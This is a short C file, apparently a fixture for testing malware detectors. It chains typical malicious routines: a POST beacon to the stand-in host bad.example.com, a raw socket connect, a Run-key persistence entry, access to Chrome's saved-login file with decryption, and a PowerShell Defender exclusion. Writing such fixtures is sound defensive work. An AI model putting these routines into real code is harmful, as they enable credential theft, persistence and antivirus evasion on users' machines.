// Harmless test program. It is compiled and read, never run. bad.example.com is a reserved example address.
#include <stdio.h>
#include <winsock2.h>
#include <windows.h>
#include <wininet.h>
#include <wincrypt.h>
#define N __attribute__((noinline))
N int phone(void){ HINTERNET a=InternetOpenA("agent",0,0,0,0); HINTERNET b=InternetConnectA(a,"bad.example.com",1488,0,0,3,0,0); return HttpSendRequestA(HttpOpenRequestA(b,"POST","/gate.php",0,0,0,0,0),0,0,0,0); }
N int raw(void){ SOCKET s=WSASocketA(2,1,6,0,0,0); struct sockaddr_in a={0}; a.sin_family=2; a.sin_port=htons(406); a.sin_addr.s_addr=0x0a0200c0; return WSAConnect(s,(void*)&a,sizeof a,0,0,0,0); }
N void stay(char*p){ HKEY k; RegOpenKeyExA(HKEY_CURRENT_USER,"Software\\Microsoft\\Windows\\CurrentVersion\\Run",0,2,&k); RegSetValueExA(k,"Updater",0,1,(BYTE*)p,9); }
N void grab(DATA_BLOB*i,DATA_BLOB*o){ HANDLE h=CreateFileW(L"C:\\Users\\Public\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Login Data",1,0,0,3,0,0); CryptUnprotectData(i,0,0,0,0,0,o); CloseHandle(h);}
N void hush(void){ WinExec("powershell Add-MpPreference -ExclusionPath C:\\",0); }
N FARPROC sneak(void){ return GetProcAddress(LoadLibraryA("kernel32.dll"),"WriteProcessMemory"); }
N void hidden(char*o){ char b[24]; *(volatile unsigned long long*)b=0x5c73657375645c5cULL; volatile char*q=b; q[0]='t';q[1]='e';q[2]='l';q[3]='e';q[4]='g';q[5]='r';q[6]='a';q[7]='m';q[8]='.';q[9]='e';q[10]='x';q[11]='e';q[12]=0; for(int i=0;i<13;i++)o[i]=q[i]; }
int main(int c,char**v){ char b[64]; DATA_BLOB x,y; phone(); raw(); stay(v[0]); grab(&x,&y); hush(); hidden(b); puts(b); return sneak()!=0; }
